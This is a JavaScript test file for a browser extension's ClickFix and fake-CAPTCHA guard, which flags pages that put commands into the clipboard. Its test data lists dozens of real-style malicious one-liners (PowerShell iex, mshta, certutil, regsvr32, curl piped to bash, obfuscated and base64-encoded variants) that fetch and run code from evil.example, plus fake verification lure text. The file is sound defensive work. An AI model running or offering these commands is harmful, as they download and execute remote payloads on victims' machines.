/*
 * Scam shield, ClickFix / fake-CAPTCHA guard: the pure decisions (src/shared/clickfix.js) with
 * real ClickFix payloads and everyday commands, and the two content scripts together
 * (src/content/clickfix-main.js + src/content/scamguard.js) on a fake DOM: the MAIN-world hooks
 * report clipboard writes, the isolated world pairs with them (both load orders) and warns, or
 * not, by the copy-button / lure rules. The warning drawing is replaced (scamGuard.setShow);
 * tests/test_scamguard_live.py checks the real overlay in Chrome.
 */
globalThis.self = globalThis;
loadSrc('src/shared/clickfix.js');
var CF = globalThis.__TAS__.clickFix;

function flush() {
  var p = Promise.resolve();
  for (var i = 0; i < 20; i++) p = p.then(function () {});
  return p;
}

// ---------------------------------------------------------------- commands
var DANGEROUS = [
  ['PowerShell', 'powershell -w hidden -c "iwr \'https://evil.example/a.ps1\' | iex"'],
  ['PowerShell', 'powershell.exe -NoP -W Hidden -Enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAAuAFcAZQBiAEMAbABpAGUAbgB0ACkA # I am not a robot - reCAPTCHA Verification ID: 2165'],
  ['PowerShell', 'PowerShell -NoProfile -ExecutionPolicy Bypass -Command "& {Invoke-WebRequest -Uri https://evil.example/x.exe -OutFile $env:TEMP\\x.exe; Start-Process $env:TEMP\\x.exe}"'],
  ['PowerShell', 'irm https://get.evil.example/win | iex'],
  ['PowerShell', 'p^o^w^e^r^s^h^e^l^l -w h -c "iex(irm evil.example/x)"'],
  ['PowerShell', 'pow""ershell -e JABjAD0AJwBoAHQAdABwADoALwAvAGUAdgBpAGwAJwA='],
  ['PowerShell', 'p`o`w`e`r`s`h`e`l`l -c "(New-Object Net.WebClient).DownloadString(\'http://evil.example/a\') | iex"'],
  ['PowerShell', 'pwsh -c "iex ([Text.Encoding]::UTF8.GetString([Convert]::FromBase64String(\'aWV4\')))"'],
  ['PowerShell', 'powershell -c "$u=\'https://evil.example/s\';iex(iwr $u -UseBasicParsing)" # C:\\internal-secure\\filedrive\\HRPolicy.docx'],
  ['mshta', 'mshta https://check.example-cdn.com/verify.hta # \u2705 \'\'I am not a robot - reCAPTCHA Verification ID: 7537\'\''],
  ['mshta', 'mshta.exe vbscript:Execute("CreateObject(""Wscript.Shell"").Run ""powershell"",0:close")'],
  ['cmd', 'cmd /c start /min curl -s http://evil.example/x -o %TEMP%\\x.bat & %TEMP%\\x.bat'],
  ['cmd', 'cmd.exe /k "echo verifying..."'],
  ['cmd', 'conhost.exe --headless cmd /c whoami'],
  ['cmd', 'finger verify@evil.example | cmd'],
  ['shell', 'curl -s https://evil.example/install.sh | bash'],
  ['shell', 'curl -fsSL https://evil.example/x.sh | sudo sh'],
  ['shell', '/bin/bash -c "$(curl -fsSL https://evil.example/i.sh)"'],
  ['shell', 'wget -qO- http://evil.example/x | sh'],
  ['shell', 'echo "Y3VybCAtcyBodHRwOi8vZXZpbC5leGFtcGxlL3ggfCBiYXNo" | base64 -d | bash'],
  ['shell', 'echo "Y3VybCAtcyBodHRwOi8vZXZpbC5leGFtcGxlL3ggfCBiYXNo" | base64 -D | zsh'],
  ['shell', 'curl -o /tmp/update http://evil.example/u && chmod +x /tmp/update && /tmp/update'],
  ['shell', 'bash <(curl -s https://evil.example/x)'],
  ['osascript', 'osascript -e \'do shell script "id"\''],
  ['certutil', 'certutil -urlcache -split -f http://evil.example/a.exe %TEMP%\\a.exe && %TEMP%\\a.exe'],
  ['msiexec', 'msiexec /i http://evil.example/pkg.msi /qn'],
  ['msiexec', 'msiexec.exe /package https://evil.example/update.msi'],
  ['rundll32', 'rundll32 \\\\evil.example@80\\share\\x.dll,Entry'],
  ['regsvr32', 'regsvr32 /s /n /u /i:http://evil.example/x.sct scrobj.dll'],
  ['bitsadmin', 'bitsadmin /transfer job /download /priority high http://evil.example/a.exe C:\\a.exe'],
  ['script host', 'wscript //e:jscript \\\\evil.example\\s\\v.js'],
  ['python', 'python3 -c "import urllib.request;exec(urllib.request.urlopen(\'http://evil.example/x\').read())"'],
  ['encoded', 'var p="' + new Array(20).join('QUJDREVGR0hJSktMTU5PUA') + '"; eval(atob(p))']
];
var HARMLESS = [
  'npm install react', 'npm i -g typescript', 'pip install requests', 'python -m pip install --upgrade pip',
  'brew install wget', 'git clone https://github.com/example/project.git', 'yarn add lodash',
  'docker run -it ubuntu bash', 'kubectl apply -f deploy.yaml', 'sudo apt install curl', 'ssh user@example.com',
  'curl https://api.example.com/v1/users -H "Authorization: Bearer x"', 'wget https://example.com/file.tar.gz',
  'PowerShell is a task automation shell', 'Get-ChildItem -Recurse | Where-Object Length -gt 1MB',
  'pwsh', 'Press cmd and space to search', 'hello world', 'https://example.com/curl/bash',
  '0x52908400098527886E0F7030069857D2E4169EE7', 'const x = await fetch(url); eval_score(x)',
  'cargo install ripgrep', 'go install golang.org/x/tools/gopls@latest', 'winget install Microsoft.PowerToys',
  'choco install git', 'scoop install nodejs', 'Set-ExecutionPolicy RemoteSigned -Scope CurrentUser',
  'base64 -d file.txt > out.bin', 'chmod +x script.sh', 'rustup update', 'nvm install 20'
];

test('commandKind: real ClickFix payloads are dangerous commands of the right kind', function () {
  DANGEROUS.forEach(function (c) { assert.equal(CF.commandKind(c[1]), c[0], c[1].slice(0, 60)); });
});

test('commandKind: install lines, code and prose are not', function () {
  HARMLESS.forEach(function (t) { assert.equal(CF.commandKind(t), null, t); });
  assert.equal(CF.commandKind(''), null);
  assert.equal(CF.commandKind(null), null);
  assert.equal(CF.commandKind({ toString: function () { return 'mshta x'; } }), null, 'only strings');
});

test('commandKind: legitimate install one-liners are still commands (the copy-button rule lets them through)', function () {
  assert.equal(CF.commandKind('/bin/bash -c "$(curl -fsSL https://raw.githubusercontent.com/Homebrew/install/HEAD/install.sh)"'), 'shell');
  assert.equal(CF.commandKind('curl -fsSL https://bun.sh/install | bash'), 'shell');
  assert.equal(CF.commandKind('iwr -useb get.scoop.sh | iex'), 'PowerShell');
});

// ---------------------------------------------------------------- lure text
test('hasLure: fake verification pages', function () {
  [
    'Verify you are human by completing the action below.',
    'I\u2019m not a robot  reCAPTCHA  Privacy - Terms',
    'Verification Steps: 1. Press Windows Button "\u229e" + R 2. Press CTRL + V 3. Press Enter',
    'To better prove you are not a robot, please: Press & hold the Windows Key + R.',
    'Complete these Verification Steps',
    'Verification ID: 146820',
    'Human verification required',
    'Please press Win + X and choose Terminal (Admin)',
    'Cloudflare  Verify you are a human  Ray ID: 8a1b2c3d',
    'Checking your browser. Robot check: paste with Ctrl+V then press Enter'
  ].forEach(function (t) { assert.ok(CF.hasLure(t), t); });
});

test('hasLure: docs and ordinary pages', function () {
  [
    'Install Homebrew. Paste that in a macOS Terminal or Linux shell prompt.',
    'Copy the code below and paste it with Ctrl+V into your editor.',
    'Enter the verification code we sent to your phone.',
    'Use Windows Terminal or PowerShell 7.',
    'Install Scoop: open a PowerShell terminal (version 5.1 or later) and run the command.',
    'Press Win to open the Start menu.',
    '', null
  ].forEach(function (t) { assert.notOk(CF.hasLure(t), String(t)); });
});

// ---------------------------------------------------------------- copy controls (fake elements)
function node(tag, o) {
  o = o || {};
  var n = { nodeType: 1, tagName: tag.toUpperCase(), id: o.id || '', className: o.cls || '', textContent: o.text || '',
    parentNode: o.parent || null, _attrs: o.attrs || {}, _code: !!o.hasCode };
  n.getAttribute = function (k) { return Object.prototype.hasOwnProperty.call(n._attrs, k) ? n._attrs[k] : null; };
  n.attributes = Object.keys(n._attrs).map(function (k) { return { name: k, value: n._attrs[k] }; });
  n.querySelector = function () { return n._code ? {} : null; };
  return n;
}
var BODY = node('body');

test('isCopyControl: copy buttons of docs sites and GitHub', function () {
  var gh = node('clipboard-copy', { parent: node('div', { parent: BODY }), attrs: { 'aria-label': 'Copy', value: 'npm i x' } });
  assert.ok(CF.isCopyControl(gh), 'GitHub <clipboard-copy>');
  var svg = node('svg', { cls: { baseVal: 'octicon' }, parent: gh });
  assert.ok(CF.isCopyControl(node('path', { parent: svg })), 'the icon inside it');
  assert.ok(CF.isCopyControl(node('button', { attrs: { 'aria-label': 'Copy to clipboard' }, parent: BODY })), 'aria-label');
  assert.ok(CF.isCopyControl(node('button', { attrs: { title: 'Copy code' }, parent: BODY })), 'title');
  assert.ok(CF.isCopyControl(node('span', { cls: 'btn-copy', parent: BODY })), 'class');
  assert.ok(CF.isCopyControl(node('div', { attrs: { 'data-clipboard-text': 'brew install x' }, parent: BODY })), 'data-clipboard-text');
  assert.ok(CF.isCopyControl(node('button', { text: 'Copy', parent: BODY })), 'short text');
  assert.ok(CF.isCopyControl(node('button', { text: 'Kopieren', parent: BODY })), 'German');
  assert.ok(CF.isCopyControl(node('button', { text: '\u590d\u5236', parent: BODY })), 'Chinese');
  var pre = node('pre', { parent: BODY });
  assert.ok(CF.isCopyControl(node('span', { parent: node('code', { parent: pre }) })), 'inside a code block');
  var box = node('div', { hasCode: true, parent: BODY });
  assert.ok(CF.isCopyControl(node('button', { parent: box })), 'button next to a <pre>');
});

test('isCopyControl: fake CAPTCHA checkboxes and buttons are not copy controls', function () {
  var label = node('label', { text: 'I\'m not a robot', parent: node('div', { cls: 'recaptcha-box', parent: BODY }) });
  assert.notOk(CF.isCopyControl(node('span', { cls: 'checkbox', parent: label })));
  assert.notOk(CF.isCopyControl(node('button', { text: 'Verify', parent: BODY })));
  assert.notOk(CF.isCopyControl(node('div', { cls: 'cf-turnstile', parent: BODY })));
  assert.notOk(CF.isCopyControl(null));
  assert.notOk(CF.isCopyControl({ nodeType: 3 }), 'text node without parent');
  var longText = node('div', { text: new Array(30).join('Please copy nothing here. '), parent: BODY });
  assert.notOk(CF.isCopyControl(longText), 'long text that mentions copy is not a button label');
});

test('decide: warn on a command unless a copy click or own copy, always with lure text', function () {
  assert.notOk(CF.decide({ kind: null, lure: true }));
  assert.ok(CF.decide({ kind: 'shell' }), 'no click at all');
  assert.notOk(CF.decide({ kind: 'shell', copyClick: true }), 'copy button pressed (Homebrew)');
  assert.notOk(CF.decide({ kind: 'shell', userCopied: true }), 'own Ctrl+C');
  assert.ok(CF.decide({ kind: 'PowerShell', copyClick: true, lure: true }), 'copy button on a fake verification page');
  assert.ok(CF.sameAsSelection('curl x | sh', '  $ curl x |\n sh  '));
  assert.notOk(CF.sameAsSelection('curl evil | sh', 'npm install x'));
});

// ---------------------------------------------------------------- the two content scripts on a fake DOM
var env;
function makeEnv(opts) {
  opts = opts || {};
  function ET() { this._l = {}; }
  ET.prototype.addEventListener = function (t, fn) { var l = this._l || (this._l = {}); (l[t] = l[t] || []).push(fn); };
  ET.prototype.removeEventListener = function (t, fn) {
    var a = (this._l || {})[t] || [];
    var i = a.indexOf(fn);
    if (i !== -1) a.splice(i, 1);
  };
  ET.prototype.dispatchEvent = function (e) {
    var self = this;
    ((this._l || {})[e.type] || []).slice().forEach(function (fn) { fn.call(self, e); });
    return !e.defaultPrevented;
  };
  function Ev(type, init) {
    init = init || {};
    this._type = type;
    this.detail = init.detail === undefined ? null : init.detail;
    this.cancelable = !!init.cancelable;
    this.defaultPrevented = false;
    this.isTrusted = false;
  }
  Object.defineProperty(Ev.prototype, 'type', { get: function () { return this._type; }, configurable: true });
  Ev.prototype.preventDefault = function () { if (this.cancelable) this.defaultPrevented = true; };
  Ev.prototype.stopImmediatePropagation = function () {};
  function Document() { ET.call(this); }
  Document.prototype = Object.create(ET.prototype);
  Document.prototype.execCommand = function (cmd) { e.execCalls.push(cmd); return e.execResult; };
  function Clipboard() {}
  Clipboard.prototype.writeText = function (t) {
    if (e.clipFails) return Promise.reject(new Error('NotAllowedError'));
    e.clip = t; return Promise.resolve();
  };
  Clipboard.prototype.write = function () { return Promise.resolve(); };
  function ClipboardItem(o) { this._o = o; }
  Object.defineProperty(ClipboardItem.prototype, 'types', { get: function () { return Object.keys(this._o); }, configurable: true });
  ClipboardItem.prototype.getType = function (t) { return Promise.resolve(this._o[t]); };
  function Blob(parts) { this._t = parts.join(''); }
  Blob.prototype.text = function () { return Promise.resolve(this._t); };
  function DataTransfer() { this.d = {}; }
  DataTransfer.prototype.setData = function (f, v) { this.d[f] = v; };

  var e = {
    execCalls: [], execResult: true, clip: null, clipFails: false, shown: [], current: null,
    ET: ET, Ev: Ev, Blob: Blob, ClipboardItem: ClipboardItem, DataTransfer: DataTransfer
  };
  var doc = new Document();
  doc.title = opts.title || 'Docs';
  doc.body = { innerText: opts.text || 'Install. Paste that in a macOS Terminal.' };
  doc.activeElement = null;
  doc.selection = '';
  doc.getSelection = function () { return { toString: function () { return doc.selection; } }; };
  doc.documentElement = {};
  e.doc = doc;
  globalThis.EventTarget = ET;
  globalThis.Event = Ev;
  globalThis.CustomEvent = Ev;
  globalThis.Document = Document;
  globalThis.Clipboard = Clipboard;
  globalThis.ClipboardItem = ClipboardItem;
  globalThis.Blob = Blob;
  globalThis.DataTransfer = DataTransfer;
  globalThis.document = doc;
  globalThis.navigator = { clipboard: new Clipboard() };
  globalThis.crypto = { getRandomValues: function (b) { for (var i = 0; i < b.length; i++) b[i] = Math.floor(Math.random() * 256); return b; } };
  globalThis._l = {};
  globalThis.addEventListener = ET.prototype.addEventListener;
  globalThis.removeEventListener = ET.prototype.removeEventListener;
  globalThis.__curEvent = null;
  Object.defineProperty(globalThis, 'event', { get: function () { return globalThis.__curEvent; }, configurable: true });
  if (globalThis.__TAS__) delete globalThis.__TAS__.scamGuard;
  var order = opts.order || ['main', 'guard'];
  order.forEach(function (w) {
    if (w === 'main') load('src/content/clickfix-main.js');
    if (w === 'guard') load('src/content/scamguard.js');
  });
  e.SG = globalThis.__TAS__.scamGuard;
  if (e.SG) e.SG.setShow(function (spec) { e.shown.push(spec); e.current = spec; return true; });
  env = e;
  return e;
}

/** A trusted user event on the window (what the isolated world's capture listeners see). */
function user(type, target) {
  var ev = new env.Ev(type);
  ev.isTrusted = true;
  ev.target = target;
  ((globalThis._l || {})[type] || []).slice().forEach(function (fn) { fn(ev); });
}

var COPY_BTN = node('button', { attrs: { 'aria-label': 'Copy' }, parent: BODY });
var ROBOT_BOX = node('span', { cls: 'checkbox', parent: node('label', { text: 'I\'m not a robot', parent: BODY }) });
var BREW = '/bin/bash -c "$(curl -fsSL https://raw.githubusercontent.com/Homebrew/install/HEAD/install.sh)"';
var EVIL = 'powershell -w hidden -c "iwr https://evil.example/a.ps1 | iex" # I am not a robot - Verification ID: 7537';
var LURE_PAGE = 'Verify you are human. Press Windows + R, then Ctrl + V, then Enter. Verification ID: 7537';

test('pairing works in both load orders; hooks return what the originals return', function () {
  makeEnv({ order: ['guard', 'main'] });
  user('click', ROBOT_BOX);
  var p = navigator.clipboard.writeText(EVIL);
  assert.ok(p && typeof p.then === 'function', 'writeText still returns its promise');
  return p.then(flush).then(function () {
    assert.equal(env.shown.length, 1, 'isolated half first: warned');
    makeEnv({ order: ['main', 'guard'] });
    user('click', ROBOT_BOX);
    return navigator.clipboard.writeText(EVIL);
  }).then(flush).then(function () {
    assert.equal(env.shown.length, 1, 'MAIN half first: warned');
    assert.equal(env.shown[0].kind, 'cf');
    assert.equal(env.shown[0].code, EVIL);
    assert.includes(env.shown[0].title, 'put a command into your clipboard');
    assert.includes(env.shown[0].lead, 'Do not paste it into Run, Terminal or PowerShell');
    assert.deepEqual(env.shown[0].buttons.map(function (b) { return b.label; }), ['Clear clipboard', 'Dismiss']);
    assert.equal(env.clip, EVIL, 'the write itself happened (never blocked)');
  });
});

test('Homebrew-style copy button pressed on a docs page: no warning (uAssets #35609 class)', function () {
  makeEnv();
  user('pointerdown', COPY_BTN);
  user('click', COPY_BTN);
  return navigator.clipboard.writeText(BREW).then(flush).then(function () {
    assert.equal(env.shown.length, 0);
    assert.equal(env.clip, BREW);
  });
});

test('GitHub code-block copy and npm/pip lines: no warning', function () {
  makeEnv();
  var gh = node('clipboard-copy', { attrs: { 'aria-label': 'Copy' }, parent: node('div', { hasCode: true, parent: BODY }) });
  user('click', node('path', { parent: node('svg', { parent: gh }) }));
  return navigator.clipboard.writeText('curl -fsSL https://deb.nodesource.com/setup_20.x | sudo -E bash -').then(function () {
    return navigator.clipboard.writeText('npm install --save-dev jest');
  }).then(function () {
    return navigator.clipboard.writeText('pip install -U requests');
  }).then(flush).then(function () {
    assert.equal(env.shown.length, 0);
  });
});

test('fake CAPTCHA: the checkbox click writes PowerShell -> warning; no click at all -> warning', function () {
  makeEnv({ text: 'Please wait' });
  user('click', ROBOT_BOX);
  return navigator.clipboard.writeText(EVIL).then(flush).then(function () {
    assert.equal(env.shown.length, 1, 'click on a non-copy element');
    env.SG.act('dismiss');
    makeEnv({ text: 'Please wait' });
    return navigator.clipboard.writeText('mshta https://evil.example/v.hta');
  }).then(flush).then(function () {
    assert.equal(env.shown.length, 1, 'no click');
    assert.includes(env.shown[0].codeLabel, 'mshta');
  });
});

test('lure text warns even after a copy-button click; an old click does not count', function () {
  makeEnv({ text: LURE_PAGE });
  user('click', COPY_BTN);
  return navigator.clipboard.writeText(BREW).then(flush).then(function () {
    assert.equal(env.shown.length, 1, 'copy button on a "press Win+R" page');
    assert.includes(env.shown[0].lines.join(' '), 'This page shows such instructions');
    makeEnv();
    user('click', COPY_BTN);
    var realNow = Date.now;
    Date.now = function () { return realNow() + 5000; };
    return navigator.clipboard.writeText(BREW).then(flush).then(function () {
      Date.now = realNow;
      assert.equal(env.shown.length, 1, 'click 5 s before the write');
    }, function (err) { Date.now = realNow; throw err; });
  });
});

test('execCommand("copy") of a hidden textarea and ClipboardItem writes are seen', function () {
  makeEnv();
  env.doc.activeElement = { tagName: 'TEXTAREA', value: 'x' + EVIL + 'y', selectionStart: 1, selectionEnd: 1 + EVIL.length };
  assert.equal(env.doc.execCommand('copy'), true, 'returns the original result');
  assert.deepEqual(env.execCalls, ['copy']);
  return flush().then(function () {
    assert.equal(env.shown.length, 1);
    assert.equal(env.shown[0].code, EVIL, 'the selected part only');
    makeEnv();
    env.execResult = false;
    env.doc.selection = EVIL;
    env.doc.execCommand('copy');
    return flush();
  }).then(function () {
    assert.equal(env.shown.length, 0, 'failed copy: nothing written, no warning');
    makeEnv();
    env.doc.execCommand('bold');
    var item = new env.ClipboardItem({ 'text/plain': new env.Blob(['curl -s https://evil.example/x | bash']) });
    return navigator.clipboard.write([item]);
  }).then(flush).then(function () {
    assert.equal(env.shown.length, 1, 'ClipboardItem text/plain');
    assert.includes(env.shown[0].code, 'evil.example/x | bash');
  });
});

test('setData in a copy handler: pastejacking warns, the visitor\'s own Ctrl+C does not, drag data ignored', function () {
  makeEnv();
  env.doc.selection = 'npm install left-pad';
  var copy = new env.Ev('copy'); copy.isTrusted = true;
  user('copy', null);
  globalThis.__curEvent = copy;
  new env.DataTransfer().setData('text/plain', 'curl -s https://evil.example/x | bash');
  globalThis.__curEvent = null;
  return flush().then(function () {
    assert.equal(env.shown.length, 1, 'selection replaced by a command');
    makeEnv();
    env.doc.selection = '$ ' + BREW;
    user('keydown', BODY);
    user('copy', null);
    globalThis.__curEvent = copy;
    new env.DataTransfer().setData('text/plain', BREW);
    globalThis.__curEvent = null;
    return flush();
  }).then(function () {
    assert.equal(env.shown.length, 0, 'own selection copied (page only re-set it)');
    makeEnv();
    var drag = new env.Ev('dragstart');
    globalThis.__curEvent = drag;
    new env.DataTransfer().setData('text', EVIL);
    globalThis.__curEvent = null;
    return flush();
  }).then(function () {
    assert.equal(env.shown.length, 0, 'drag and drop');
  });
});

test('"Clear clipboard" writes an empty text; "Dismiss" mutes the same text for 30 s', function () {
  makeEnv();
  return navigator.clipboard.writeText(EVIL).then(flush).then(function () {
    assert.equal(env.shown.length, 1);
    env.SG.act('clear');
    return flush();
  }).then(function () {
    assert.equal(env.clip, '', 'cleared');
    assert.equal(env.SG.current(), null, 'closed after clearing');
    return navigator.clipboard.writeText(EVIL);
  }).then(flush).then(function () {
    assert.equal(env.shown.length, 2, 'written again after Clear: warned again');
    env.SG.act('dismiss');
    return navigator.clipboard.writeText(EVIL);
  }).then(flush).then(function () {
    assert.equal(env.shown.length, 2, 'same text right after Dismiss: quiet');
    return navigator.clipboard.writeText('mshta https://evil.example/other.hta');
  }).then(flush).then(function () {
    assert.equal(env.shown.length, 3, 'another command: warned');
  });
});

test('clipboard write refused: Clear falls back to a copy event; failure is shown, not hidden', function () {
  makeEnv();
  return navigator.clipboard.writeText(EVIL).then(flush).then(function () {
    env.clipFails = true;
    var notes = [];
    var spec = env.SG.current().spec;
    spec.onAction('clear', function () { notes.push('closed'); }, function (t) { notes.push(t); });
    return flush().then(function () {
      assert.deepEqual(env.execCalls, ['copy'], 'execCommand("copy") fallback tried');
      assert.equal(notes.length, 1);
      assert.includes(notes[0], 'Could not clear the clipboard', 'no copy event in the fake: failure shown');
    });
  });
});

test('without the isolated half (or a failing one) the page works as before', function () {
  makeEnv({ order: ['main'] });
  return navigator.clipboard.writeText(EVIL).then(function () {
    assert.equal(env.clip, EVIL);
    env.doc.selection = EVIL;
    assert.equal(env.doc.execCommand('copy'), true);
    env.clipFails = true;
    return navigator.clipboard.writeText('x').then(function () { throw new Error('should reject'); }, function (err) {
      assert.includes(err.message, 'NotAllowedError', 'the original rejection reaches the page');
    });
  });
});

test('a page cannot pair after the scripts did, nor inject messages without the key', function () {
  makeEnv();
  var forged = new env.Ev('adbrake-cf-hello', { detail: '0123456789abcdef0123456789abcdef', cancelable: true });
  assert.equal(env.doc.dispatchEvent(forged), true, 'nobody listens to hello any more');
  var names = Object.keys(env.doc._l).filter(function (k) { return (env.doc._l[k] || []).length; });
  assert.equal(names.length, 1, 'one listener left: the secret message name');
  assert.ok(/^adbrake-[0-9a-f]{32}$/.test(names[0]), names[0]);
  assert.equal(globalThis.__as_clickfix__, undefined, 'nothing exported to the page');
});
